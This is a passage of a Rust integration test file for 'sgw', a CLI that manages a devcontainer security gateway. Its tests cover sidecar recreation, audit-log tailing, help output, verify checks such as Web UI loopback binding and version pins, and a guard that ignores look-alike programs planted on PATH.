        .env("FAKE_CRASHING", "sekimore-github")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("the sidecar notes (proj-notes-1) is the container from before"),
        "{stderr}"
    );
    assert!(
        stderr.contains(
            "the sidecar sekimore-github (proj-sekimore-github-1) does not stay up: running, restarted 3 times"
        ),
        "{stderr}"
    );
    assert!(
        stdout.contains("recreated: sekimore-confluence (proj-sekimore-confluence-1)"),
        "{stdout}"
    );
    assert!(
        !stdout.contains("recreated: notes") && !stdout.contains("recreated: sekimore-github"),
        "{stdout}"
    );
}

/// #731: every running container of a service with replicas is acted on and named.
#[test]
fn a_sidecar_with_replicas_has_each_container_named() {
    for cmd in [&["recreate", "--sidecars"][..], &["restart", "--sidecars"]] {
        let f = fixture();
        let out = sgw(&f, cmd)
            .env("FAKE_COMPOSE_JSON", STACK_JSON)
            .env("FAKE_PER_SERVICE", "1")
            .env("FAKE_REPLICAS", "notes")
            .output()
            .unwrap();
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(
            out.status.success(),
            "{cmd:?}: {stdout}{}",
            String::from_utf8_lossy(&out.stderr)
        );
        for name in ["proj-notes-1", "proj-notes-2"] {
            assert!(
                stdout.contains(&format!(": notes ({name})")),
                "{cmd:?}: {stdout}"
            );
        }
    }
}

/// #731, #741: compose that cannot read the files is said, and nothing is recreated or restarted:
/// the settings that weaken isolation cannot be checked (it used to restart the gateway anyway).
#[test]
fn a_compose_that_cannot_be_read_stops_recreate_and_restart() {
    for cmd in [&["recreate", "--sidecars"][..], &["restart"]] {
        let f = fixture();
        let out = sgw(&f, cmd).env("FAKE_COMPOSE_FAIL", "1").output().unwrap();
        let stdout = String::from_utf8_lossy(&out.stdout);
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{cmd:?}: {stdout}{stderr}");
        assert!(
            stderr.contains("docker compose config could not read the project's files")
                && stderr.contains("no configuration file provided")
                && stderr.contains("Nothing was done"),
            "{stderr}"
        );
        assert!(!stdout.contains("nothing to do"), "{stdout}");
        let log = log(&f);
        assert!(!log.contains(" up -d"), "{log}");
        assert!(!log.contains("restart cid123"), "{log}");
    }
}

/// #731: the sidecars alone, with the compose declaring a gateway image other than the running
/// one: said, since the sidecars move to it without the gateway.
#[test]
fn recreate_sidecars_says_when_they_would_leave_the_gateway_behind() {
    let f = fixture();
    let out = sgw(&f, &["recreate", "--sidecars"])
        .env("FAKE_COMPOSE_JSON", STACK_JSON)
        .env("FAKE_PER_SERVICE", "1")
        .env(
            "FAKE_DECLARED_IMAGE",
            "ghcr.io/amakata/sekimore-gw:0.3.2\\n",
        )
        .output()
        .unwrap();
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(out.status.success(), "{stderr}");
    assert!(
        stderr.contains("the gateway runs ghcr.io/amakata/sekimore-gw:0.2.46, the compose declares ghcr.io/amakata/sekimore-gw:0.3.2"),
        "{stderr}"
    );
    let f = fixture();
    let out = sgw(&f, &["recreate", "--sidecars"])
        .env("FAKE_COMPOSE_JSON", STACK_JSON)
        .env("FAKE_PER_SERVICE", "1")
        .output()
        .unwrap();
    assert!(!String::from_utf8_lossy(&out.stderr).contains("the gateway runs"));
}

/// #731: a project whose compose has no sidecar gets the output it had: nothing more is started,
/// restarted or said.
#[test]
fn a_stack_without_sidecars_is_restarted_and_recreated_as_before() {
    let json = r#"{"services":{"sekimore-gw":{"image":"ghcr.io/amakata/sekimore-gw:0.3.2"},"dev":{"build":{}}}}"#;
    for cmd in [&["restart"][..], &["recreate", "--no-unlock"]] {
        let f = fixture();
        let out = sgw(&f, cmd)
            .env("FAKE_COMPOSE_JSON", json)
            .env("FAKE_PER_SERVICE", "1")
            .output()
            .unwrap();
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(out.status.success(), "{cmd:?}: {stdout}");
        let log = log(&f);
        assert!(
            !log.contains("--no-deps") && !log.contains("restart sc-"),
            "{log}"
        );
        assert!(!stdout.contains("sidecars:"), "{stdout}");
        assert!(!stdout.contains("no sidecar service"), "{stdout}");
    }
}

/// 0.3.0-alpha.5: the wait after a recreate asks the relay (`ready`); Python, which the gateway is
/// losing, only when the relay has no `ready`.
#[test]
fn recreate_waits_on_the_relay_and_on_python_only_in_an_older_gateway() {
    let f = fixture();
    let out = sgw(&f, &["recreate", "--no-unlock"]).output().unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let first = log(&f);
    assert!(
        first.contains("exec cid123 sekimore-relay ready\n"),
        "{first}"
    );
    assert!(!first.contains("python"), "{first}");
    assert!(String::from_utf8_lossy(&out.stdout).contains(" ok"));

    let f = fixture();
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .env("FAKE_OLD_GATEWAY", "1")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let log = log(&f);
    let ready = position(&log, "exec cid123 sekimore-relay ready\n");
    let python = position(&log, "exec cid123 python -c import urllib.request");
    assert!(ready < python, "{log}");
    // asked once: an old gateway is not asked again on the next try
    assert_eq!(log.matches("sekimore-relay ready").count(), 1, "{log}");
}

/// #827: `sgw gw audit` starts with the last 50 lines, the last `--tail N`, or the whole log with
/// `--all`, and follows it; `--tail` and `--all` together are refused.
#[test]
fn audit_starts_with_the_tail_asked_for_or_the_whole_log() {
    for (args, expected) in [
        (
            &["gw", "audit"][..],
            "tail -n 50 -f /data/relay/audit.jsonl\n",
        ),
        (
            &["gw", "audit", "--tail", "7"][..],
            "tail -n 7 -f /data/relay/audit.jsonl\n",
        ),
        (
            &["gw", "audit", "--all"][..],
            "tail -n +1 -f /data/relay/audit.jsonl\n",
        ),
    ] {
        let f = fixture();
        let out = sgw(&f, args).output().unwrap();
        assert!(
            out.status.success(),
            "{args:?}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        let log = log(&f);
        let exec: Vec<&str> = log
            .lines()
            .filter(|l| l.starts_with("exec") && l.contains(" tail "))
            .collect();
        assert_eq!(exec.len(), 1, "{args:?}: {log}");
        assert!(
            format!("{}\n", exec[0]).ends_with(&format!("cid123 {expected}")),
            "{args:?}: {log}"
        );
    }
    let f = fixture();
    let out = sgw(&f, &["gw", "audit", "--tail", "7", "--all"])
        .output()
        .unwrap();
    assert!(!out.status.success());
    assert!(!log(&f).contains(" tail "), "{}", log(&f));
    for bad in ["-1", "x"] {
        let out = sgw(&f, &["gw", "audit", "--tail", bad]).output().unwrap();
        assert!(!out.status.success(), "--tail {bad}");
    }
}

/// 0.3.0-alpha.5: `maint` runs in the relay where the gateway has it, through Python where it
/// does not; which one is asked without running the command.
#[test]
fn maint_commands_run_in_the_relay_and_in_python_only_in_an_older_gateway() {
    let f = fixture();
    let out = sgw(&f, &["gw", "db-stats", "--json"]).output().unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let first = log(&f);
    let probe = position(&first, "exec -i cid123 sekimore-relay maint --help\n");
    let run = position(
        &first,
        "exec -i cid123 sekimore-relay maint db-stats --json\n",
    );
    assert!(probe < run, "{first}");
    assert!(!first.contains("src.maint"), "{first}");

    let f = fixture();
    let out = sgw(&f, &["gw", "reload-freeze"])
        .env("FAKE_OLD_GATEWAY", "1")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let log = log(&f);
    assert!(
        log.contains("exec -i cid123 python -m src.maint reload-freeze\n"),
        "{log}"
    );
    assert!(!log.contains("sekimore-relay maint reload-freeze"), "{log}");
}

/// #480: a project without command sidecars runs no second compose up.
#[test]
fn recreate_without_sidecars_starts_nothing_more() {
    let f = fixture();
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .env("FAKE_CONFIG", "relay:\\n  project: {name: p}\\n")
        .env("FAKE_SERVICES", "dev\\nsekimore-gw\\n")
        .output()
        .unwrap();
    assert!(out.status.success());
    let log = log(&f);
    assert!(!log.contains("--no-deps"), "{log}");
    assert!(
        log.contains(" up -d --force-recreate --remove-orphans sekimore-gw\n"),
        "{log}"
    );
    assert!(!String::from_utf8_lossy(&out.stdout).contains("relay.sidecars"));
}

#[test]
fn recreate_names_every_compose_file_the_container_was_created_with() {
    let f = fixture();
    let dc = f.project.join(".devcontainer");
    std::fs::write(dc.join("docker-compose.relay.yml"), "services: {}\n").unwrap();
    let out = sgw(&f, &["recreate", "--no-unlock"]).output().unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let log = log(&f);
    let up = log
        .lines()
        .find(|l| l.contains(" up -d --force-recreate --remove-orphans sekimore-gw"))
        .unwrap_or_else(|| panic!("no compose up in {log}"));
    // #632: the orphans it removes are this compose project's (`-p`), against these files
    assert!(
        up.starts_with("compose -p proj_devcontainer --project-directory "),
        "{up}"
    );
    assert!(
        up.contains(&format!("-f {}", dc.join("docker-compose.yml").display())),
        "{up}"
    );
    assert!(
        up.contains(&format!(
            "-f {}",
            dc.join("docker-compose.relay.yml").display()
        )),
        "{up}"
    );
    assert!(
        log.contains("pull ghcr.io/amakata/sekimore-gw:0.2.46\n"),
        "{log}"
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("the store was left locked"), "{stdout}");
    // #274: the running dev container (the fake docker lists one) is pointed at the new
    // gateway by the setup, whatever --no-unlock says (#881: after the unlock, when there is one)
    let setup = log
        .lines()
        .position(|l| l.starts_with("exec -i -u vscode cid123 sh -c set -e"))
        .unwrap_or_else(|| panic!("no setup in dev after the recreate: {log}"));
    let up_at = log
        .lines()
        .position(|l| l.contains(" up -d --force-recreate --remove-orphans sekimore-gw"))
        .unwrap();
    assert!(
        setup > up_at,
        "the setup runs after the gateway is up: {log}"
    );
    assert!(log.contains("sgw-agent setup"), "{log}");
    assert!(
        stdout.contains("pointing the running dev container at the new gateway"),
        "{stdout}"
    );
}

#[test]
fn down_removes_the_whole_stack_with_every_compose_file_and_the_orphans() {
    let f = fixture();
    let dc = f.project.join(".devcontainer");
    std::fs::write(dc.join("docker-compose.relay.yml"), "services: {}\n").unwrap();
    let out = sgw(&f, &["down"]).output().unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let log = log(&f);
    let down = log
        .lines()
        .find(|l| l.starts_with("compose "))
        .unwrap_or_else(|| panic!("no compose in {log}"));
    assert_eq!(
        down,
        format!(
            "compose -p proj_devcontainer --project-directory {dc} -f {dc}/docker-compose.yml -f {dc}/docker-compose.relay.yml down --remove-orphans",
            dc = dc.display()
        )
    );
}

#[test]
fn down_with_no_container_left_names_the_stack_the_way_dev_containers_does() {
    let f = fixture();
    let dc = f.project.join(".devcontainer");
    let out = sgw(&f, &["down"])
        .env("FAKE_EMPTY_STACK", "1")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let log = log(&f);
    assert!(!log.contains("inspect"), "no label to read: {log}");
    let down = log
        .lines()
        .find(|l| l.starts_with("compose "))
        .unwrap_or_else(|| panic!("no compose in {log}"));
    assert_eq!(
        down,
        format!(
            "compose -p proj_devcontainer --project-directory {dc} -f {dc}/docker-compose.yml down --remove-orphans",
            dc = dc.display()
        )
    );
}

#[test]
fn a_group_and_its_leaf_run_the_flat_command() {
    let f = fixture();
    let out = sgw(&f, &["store", "status"]).output().unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        log(&f).contains(" sekimore-relay store-status\n"),
        "{}",
        log(&f)
    );
    let out = sgw(&f, &["token", "list"]).output().unwrap();
    assert!(out.status.success());
    assert!(log(&f).contains(" sekimore-relay tokens\n"), "{}", log(&f));
    let out = sgw(&f, &["gw", "project"]).output().unwrap();
    assert_eq!(
        String::from_utf8_lossy(&out.stdout).trim(),
        "proj_devcontainer"
    );
    // dev is a group and the flat command that runs anything in dev; anything but a leaf is the latter
    let out = sgw(&f, &["dev", "cat", "/etc/hostname"]).output().unwrap();
    assert!(out.status.success());
    assert!(log(&f).contains("cat /etc/hostname"), "{}", log(&f));
}

#[test]
fn a_group_alone_lists_its_commands_and_an_unknown_leaf_is_refused() {
    let f = fixture();
    for args in [&["store"][..], &["store", "--help"], &["store", "-h"]] {
        let out = sgw(&f, args).output().unwrap();
        assert!(out.status.success(), "{args:?}");
        let text = String::from_utf8_lossy(&out.stdout);
        assert!(text.contains("sgw store <COMMAND>"), "{text}");
        assert!(
            text.contains("\n  unlock ") && text.contains("\n  keychain-set "),
            "{text}"
        );
        assert!(!text.contains("login"), "{text}");
    }
    let out = sgw(&f, &["store", "foo"]).output().unwrap();
    assert_eq!(out.status.code(), Some(2));
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(
        err.contains("no command 'foo'") && err.contains("\n  unlock "),
        "{err}"
    );
    assert!(log(&f).is_empty(), "nothing ran: {}", log(&f));
}

#[test]
fn a_commands_own_help_spells_it_with_its_group() {
    let f = fixture();
    let out = sgw(&f, &["store", "export", "--help"]).output().unwrap();
    let text = String::from_utf8_lossy(&out.stdout);
    assert!(text.contains("Usage: sgw store export "), "{text}");
    let out = sgw(&f, &["recreate", "--help"]).output().unwrap();
    let text = String::from_utf8_lossy(&out.stdout);
    assert!(text.contains("Usage: sgw gw recreate"), "{text}");
    let out = sgw(&f, &["init", "--help"]).output().unwrap();
    let text = String::from_utf8_lossy(&out.stdout);
    assert!(text.contains("Usage: sgw init"), "{text}");
}

#[test]
fn help_lists_the_commands_by_group() {
    let f = fixture();
    let out = sgw(&f, &["--help"]).output().unwrap();
    let text = String::from_utf8_lossy(&out.stdout);
    let at = |s: &str| text.find(s).unwrap_or_else(|| panic!("no {s:?} in {text}"));
    assert!(
        at("Commands:") < at("\n  init ") && at("\n  init ") < at("\nstore "),
        "{text}"
    );
    assert!(
        at("\nstore ") < at("\n  unlock ") && at("\n  unlock ") < at("\ngithub "),
        "{text}"
    );
    assert!(
        at("\ngw ") < at("\n  recreate ") && at("\n  recreate ") < at("\ndev "),
        "{text}"
    );
    assert!(text.contains("sgw unlock is sgw store unlock"), "{text}");
    // #634: the commands whose name alone is another word are named
    assert!(
        text.contains("sgw store-status (store status)")
            && text.contains("sgw store-export (store export)")
            && text.contains("sgw tokens (token list)")
            && text.contains("sgw dev (dev shell)"),
        "{text}"
    );
    assert!(
        text.contains("Usage: sgw [OPTIONS] <COMMAND> [ARGS]"),
        "{text}"
    );
    assert!(text.contains("Options:"), "{text}");
    // no flat command is listed on its own: the groups are the listing
    assert!(!text.contains("\n  store-status "), "{text}");
    // bare sgw: the help, the way clap's arg_required_else_help gives it (stderr, exit 2)
    let out = sgw(&f, &[]).output().unwrap();
    assert_eq!(out.status.code(), Some(2));
    assert!(
        String::from_utf8_lossy(&out.stderr).contains("\nstore "),
        "bare sgw prints the help"
    );
}

#[test]
fn help_is_in_the_language_asked_for() {
    let f = fixture();
    let out = sgw(&f, &["--help"]).output().unwrap();
    assert!(out.status.success());
    let en = String::from_utf8_lossy(&out.stdout);
    assert!(en.contains("unlock the secret store"), "{en}");
    let out = sgw(&f, &["--help"])
        .env("SEKIMORE_LANG", "ja")
        .output()
        .unwrap();
    let ja = String::from_utf8_lossy(&out.stdout);
    assert!(ja.contains("秘密ストアを解錠する"), "{ja}");
}

/// `verify` runs every item for a dev container, names the ledger rows, and fails when the
/// answers are missing (the fake docker answers nothing to exec).
#[test]
fn verify_reports_every_item_with_its_ledger_rows() {
    let f = fixture();
    let out = sgw(&f, &["verify"]).output().unwrap();
    assert_eq!(out.status.code(), Some(1));
    let stdout = String::from_utf8_lossy(&out.stdout);
    // #355: a passing item is one line, a failing one a heading with what it said; both carry
    // the item's ledger rows
    for line in [
        "OK   gateway: the configuration loads and the relay's state (sgw config, sgw check)",
        "OK   dev: only the gateway's filtered signing key may be reachable (dev's own answer) [dev.signing]",
        "== dev: /etc/resolv.conf names the gateway (dev's own answer) [dev.dns]",
        "OK   gateway: the secret store [operator.store]",
        "== dev: git ls-remote through the relay (first repo of the project) [dev.relay.ssh, relay.ssh.upstream]",
        "== dev: a root process must not route past the gateway (host-side FORWARD rules, gateway 0.2.37) [dev.egress.route_past_gateway]",
    ] {
        assert!(
            stdout.lines().any(|l| l == line),
            "missing {line} in {stdout}"
        );
    }
    // what a passing item said stays out of the way
    assert!(!stdout.contains("OK: "), "{stdout}");
    assert!(stdout.contains("verify: FAILED"), "{stdout}");
    assert!(
        stdout.contains("[dev.passthrough, passthrough.upstream]: no 443 target configured"),
        "{stdout}"
    );
}

/// #750: the Web UI published beyond the host's loopback is a warning naming the bindings and
/// the line to write; on loopback, or not published, the item passes. Read off the running
/// container, so a project's own spelling of the port is covered.
#[test]
fn verify_warns_when_the_web_ui_is_published_beyond_loopback() {
    let f = fixture();
    let title = "host: the gateway's Web UI is published on loopback only [operator.webui]";
    let item = |port: Option<&str>| {
        let mut c = sgw(&f, &["verify"]);
        if let Some(p) = port {
            c.env("FAKE_PORT", p);
        }
        let out = c.output().unwrap();
        let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
        // the item's block: its heading to the blank line after it
        let block: Vec<String> = stdout
            .lines()
            .skip_while(|l| *l != format!("== {title}"))
            .take_while(|l| !l.is_empty())
            .map(str::to_string)
            .collect();
        (stdout, block)
    };
    // the old template's "8080:8080", as docker reports it (the fake's default, host port 8091)
    let (stdout, block) = item(None);
    assert_eq!(
        block,
        [
            format!("== {title}"),
            "WARN: the Web UI is published on 0.0.0.0:8091, [::]:8091, beyond this host's loopback, and answers without authentication. In the gateway's ports in the project's compose file, publish it as \"127.0.0.1:8091:8080\", then run: sgw recreate".to_string(),
        ],
        "{stdout}"
    );
    // loopback and a LAN address: only the LAN one is named
    let (stdout, block) = item(Some("127.0.0.1:8080\\n192.168.1.5:8080\\n"));
    assert!(
        block.get(1).is_some_and(|l| l.starts_with(
            "WARN: the Web UI is published on 192.168.1.5:8080, beyond this host's loopback"
        )),
        "{stdout}"
    );
    // docker failing is not "unpublished": the item fails, saying why
    let (stdout, block) = item(Some("fail"));
    assert!(
        block
            .iter()
            .any(|l| l.starts_with("❌ FAIL:") && l.contains("Cannot connect to the Docker daemon")),
        "{stdout}"
    );
    // the template's "127.0.0.1:8080:8080", and both loopbacks: one line, passing
    // unpublished: docker exits 1 with "Error: No public port …", or lowercase in a newer CLI
    for port in [
        "127.0.0.1:8080\\n",
        "127.0.0.1:8080\\n[::1]:8080\\n",
        "",
        "none-lower",
    ] {
        let (stdout, block) = item(Some(port));
        assert!(block.is_empty(), "{port}: {stdout}");
        assert!(
            stdout.lines().any(|l| l == format!("OK   {title}")),
            "{port}: {stdout}"
        );
    }
}

/// #799: a program that logs it was run, with its arguments, to `marker`.
fn planted(dir: &Path, name: &str, marker: &Path) {
    std::fs::create_dir_all(dir).unwrap();
    write_executable(
        &dir.join(name),
        format!(
            "#!/bin/sh\necho \"{name} $*\" >> \"{}\"\n",
            marker.display()
        )
        .as_bytes(),
    );
}

/// #750: `sgw web` opens the port the gateway publishes, on loopback as before. #799: with the
/// system's opener (`open` on macOS, `xdg-open` elsewhere) and the system's PATH; one earlier on
/// PATH is never run.
#[test]
fn web_opens_the_published_port() {
    let f = fixture();
    let opened = f._tmp.path().join("opened");
    let sys = f._tmp.path().join("sys");
    std::fs::create_dir_all(&sys).unwrap();
    let opener = if cfg!(target_os = "macos") {
        "open"
    } else {
        "xdg-open"
    };
    write_executable(
        &sys.join(opener),
        format!(
            "#!/bin/sh\nprintf '%s %s\\n' \"$1\" \"$PATH\" >> '{}'\n",
            opened.display()
        )
        .as_bytes(),
    );
    let marker = f._tmp.path().join("planted.log");
    for name in ["open", "xdg-open"] {
        planted(&f.bin, name, &marker);
    }
    let out = sgw(&f, &["web"])
        .env("FAKE_PORT", "127.0.0.1:8090\\n")
        .env("SGW_TEST_SYSTEM_BIN_DIRS", &sys)
        .output()
        .unwrap();
    assert!(
        !marker.exists(),
        "{}",
        std::fs::read_to_string(&marker).unwrap()
    );
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(
        String::from_utf8_lossy(&out.stdout).trim(),
        "http://127.0.0.1:8090"
    );
    assert_eq!(
        std::fs::read_to_string(&opened).unwrap().trim(),
        format!("http://127.0.0.1:8090 {}", sys.display())
    );
}

/// #799: the programs `sgw verify` runs on the host (`pgrep`, `ssh-add`) are the system's; ones
/// earlier on PATH, in a directory of the home, are never run.
#[test]
fn verify_never_runs_a_pgrep_or_ssh_add_found_on_path() {
    let f = fixture();
    let marker = f._tmp.path().join("planted.log");
    let home_bin = f._tmp.path().join("home/.local/bin");
    for name in ["pgrep", "ssh-add", "ps", "grep"] {
        planted(&home_bin, name, &marker);
    }
    // an agent socket named in .env, so ssh-add is asked of it
    let socks = f._tmp.path().join("agent");
    std::fs::create_dir_all(&socks).unwrap();
    // bound and closed: the file is there, and nothing answers (ssh-add fails at once)
    drop(std::os::unix::net::UnixListener::bind(socks.join("agent.sock")).unwrap());
    let env = f.project.join(".devcontainer/.env");
    let mut dotenv = std::fs::read_to_string(&env).unwrap_or_default();
    dotenv.push_str(&format!("\nSEKIMORE_AGENT_SOCK={}\n", socks.display()));
    std::fs::write(&env, dotenv).unwrap();
    let path = format!(
        "{}:{}:{}",
        home_bin.display(),
        f.bin.display(),
        std::env::var("PATH").unwrap_or_default()
    );
    let out = sgw(&f, &["verify"])
        .env("HOME", f._tmp.path().join("home"))
        .env("PATH", &path)
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert!(
        !marker.exists(),
        "{}",
        std::fs::read_to_string(&marker).unwrap()
    );
    // the item ran: the real ssh-add asked the socket (nothing answers it), or there is none
    assert!(
        stdout.contains("no agent answers at") || stdout.contains("ssh-add is not available"),
        "{stdout}"
    );

    // the ones in the system's directories are the ones run
    let sys = f._tmp.path().join("sys");
    let ran = f._tmp.path().join("system.log");
    for name in ["pgrep", "ssh-add"] {
        planted(&sys, name, &ran);
    }
    let out = sgw(&f, &["verify"])
        .env("HOME", f._tmp.path().join("home"))
        .env("PATH", &path)
        .env("SGW_TEST_SYSTEM_BIN_DIRS", &sys)
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert!(!marker.exists());
    let ran = std::fs::read_to_string(&ran).unwrap_or_default();
    assert!(ran.contains("ssh-add -l"), "{ran}\n{stdout}");
    if Path::new("/proc/self/environ").exists() {
        assert!(ran.contains("pgrep -f"), "{ran}\n{stdout}");
    }
}

/// #521: the gateway, its sidecar and dev's base, each against the version the project pins;
/// an old gateway beside a rebuilt dev fails with `sgw recreate`
#[test]
fn verify_compares_each_part_with_its_pin() {
    let f = fixture();
    let dc = f.project.join(".devcontainer");
    std::fs::write(
        dc.join("docker-compose.yml"),
        "services:\n  sekimore-gw:\n    image: ghcr.io/amakata/sekimore-gw:0.3.0-alpha.8\n",
    )
    .unwrap();
    std::fs::write(
        dc.join("Dockerfile"),
        "FROM ghcr.io/amakata/sgw-devcontainer-base:0.3.0-alpha.8-trixie\n",
    )
    .unwrap();
    let title = "sgw, gateway, sidecars and dev's base: on the versions the project pins";
    let out = sgw(&f, &["verify"]).output().unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.lines().any(|l| l == format!("OK   {title}")),
        "{stdout}"
    );
    let out = sgw(&f, &["verify"])
        .env("FAKE_GW_VERSION", "0.3.0-alpha.7")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert_eq!(out.status.code(), Some(1));
    for line in [
        format!("== {title}"),
        "❌ FAIL: the gateway runs 0.3.0-alpha.7, docker-compose.yml pins 0.3.0-alpha.8: run sgw recreate on the host".to_string(),
    ] {
        assert!(stdout.lines().any(|l| l == line), "missing {line} in {stdout}");
    }
    let out = sgw(&f, &["verify"])
        .env("FAKE_DEV_VERSION", "0.3.0-alpha.7")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.lines().any(|l| l
            == "❌ FAIL: dev's base runs 0.3.0-alpha.7, the Dockerfile pins 0.3.0-alpha.8: Rebuild Container"),
        "{stdout}"
    );
}

/// #598: an sgw older than the project's pins says so with `sgw update`: a failed item in
/// `verify`, a line on stderr in `recreate` and `check`, which go on. As new as the pins: silent.
#[test]
fn an_sgw_older_than_the_pins_says_so() {
    let sgw_v = env!("CARGO_PKG_VERSION");
    let f = fixture();
    let dc = f.project.join(".devcontainer");
    std::fs::write(
        dc.join("docker-compose.yml"),
        "services:\n  sekimore-gw:\n    image: ghcr.io/amakata/sekimore-gw:99.0.0\n",
    )
    .unwrap();
    std::fs::write(f.project.join("sgw.toml"), "version = \"99.1.0\"\n").unwrap();
    let out = sgw(&f, &["verify"]).output().unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert_eq!(out.status.code(), Some(1));
    let line = format!(
        "❌ FAIL: sgw {sgw_v} is older than the project's pin, 99.1.0 (sgw.toml), so checks added since may be missing: run sgw update on the host"
    );
    assert!(
        stdout.lines().any(|l| l == line),
        "missing {line} in {stdout}"
    );
    let said =
        format!("sgw {sgw_v} is older than the project's pin, 99.1.0 (sgw.toml): run sgw update");
    for cmd in [&["check"][..], &["recreate", "--no-unlock"]] {
        let out = sgw(&f, cmd).output().unwrap();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(stderr.lines().any(|l| l == said), "{cmd:?}: {stderr}");
        assert!(out.status.success(), "{cmd:?}: {stderr}");
    }
    // the compose file alone, and a pin this sgw has reached
    std::fs::remove_file(f.project.join("sgw.toml")).unwrap();
    let out = sgw(&f, &["check"]).output().unwrap();
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains("older than the project's pin, 99.0.0 (docker-compose.yml)"),
        "{stderr}"
    );
    std::fs::write(
        dc.join("docker-compose.yml"),
        format!("services:\n  sekimore-gw:\n    image: ghcr.io/amakata/sekimore-gw:{sgw_v}\n"),
    )
    .unwrap();
    for cmd in [&["check"][..], &["recreate", "--no-unlock"], &["verify"]] {
        let out = sgw(&f, cmd).output().unwrap();
        let all = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        assert!(
            !all.contains("older than the project's pin"),
            "{cmd:?}: {all}"
        );
    }
}

/// #793: the gateway allows nothing until the host approves config.yml, so `init`'s next steps
/// say `sgw restart` after the container is opened and before the rest, in both languages.
#[test]
fn init_says_to_approve_config_yml_with_restart_before_unlock() {
    let f = fixture();
    for (lang, dir, restart) in [
        ("en", "next-en", "sgw restart     # approve config.yml"),
        ("ja", "next-ja", "sgw restart     # config.yml を承認する"),
    ] {
        let dir = f._tmp.path().join(dir);
        let out = sgw(&f, &["init", dir.to_str().unwrap()])
            .env("SEKIMORE_LANG", lang)
            .output()
            .unwrap();
        let (stdout, stderr) = text(&out);
        assert!(out.status.success(), "{lang}: {stderr}");
        let at = |s: &str| stdout.find(s).unwrap_or_else(|| panic!("{s} in {stdout}"));
        assert!(at("Reopen in Container") < at(restart), "{lang}: {stdout}");
        assert!(at(restart) < at("sgw unlock "), "{lang}: {stdout}");
        assert!(at("sgw unlock ") < at("sgw verify "), "{lang}: {stdout}");
    }
}

/// `init` makes a project the other commands then find, and refuses to run twice over it.
#[test]
fn init_writes_the_template_and_the_project_is_then_found() {
    let f = fixture();
    let dir = f._tmp.path().join("fresh");
    let out = sgw(
        &f,
        &["init", "--target", "devcontainer", dir.to_str().unwrap()],
    )
    .output()
    .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains(".devcontainer/docker-compose.yml"),
        "{stdout}"
    );
    assert!(stdout.contains("sgw verify"), "{stdout}");
    // init writes both: the project's own config.yml to run with, and the sample beside it,
    // which is what update keeps current
    assert!(dir.join(".devcontainer/config/config.yml").is_file());
    assert!(dir.join(".devcontainer/config/config.sample.yml").is_file());
    assert!(dir.join(".devcontainer/.env").is_file());
    // no mise layer: sgw is the operator's tool (#234 stage 3)
    assert!(
        !dir.join(".devcontainer/sgw").exists(),
        "no .devcontainer/sgw/"
    );
    assert!(!dir.join("mise.toml").exists(), "no mise.toml");
    // #750: the Web UI on the host's loopback only
    let compose = std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap();
    assert!(
        compose
            .lines()
            .any(|l| l.trim() == "- \"127.0.0.1:8080:8080\""),
        "{compose}"
    );
    assert!(!compose.contains("\"8080:8080\""), "{compose}");
    // sgw.toml records every template file as written
    let toml = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    assert!(
        toml.contains(&format!("version = \"{}\"", env!("CARGO_PKG_VERSION"))),
        "{toml}"
    );
    for path in [
        ".devcontainer/docker-compose.yml",
        ".devcontainer/Dockerfile",
        ".devcontainer/config/config.sample.yml",
        ".devcontainer/devcontainer.json",
    ] {
        assert!(
            toml.contains(&format!("\"{path}\" = \"")),
            "{path} in {toml}"
        );
    }
    // the files the project owns are copies of a sample, not template files: a sha for one
    // would be the sample's while the real file differs, and so read as changed for ever
    for path in [".devcontainer/.env", ".devcontainer/config/config.yml"] {
        assert!(
            !toml.contains(&format!("\"{path}\" = \"")),
            "{path} is the project's, not a template file: {toml}"
        );
    }
    // found from a subdirectory of it, like any project
    let sub = dir.join("src");
    std::fs::create_dir_all(&sub).unwrap();
    let out = sgw(&f, &["check"])
        .current_dir(&sub)
        // the fake's gateway is this project's, not the fixture's
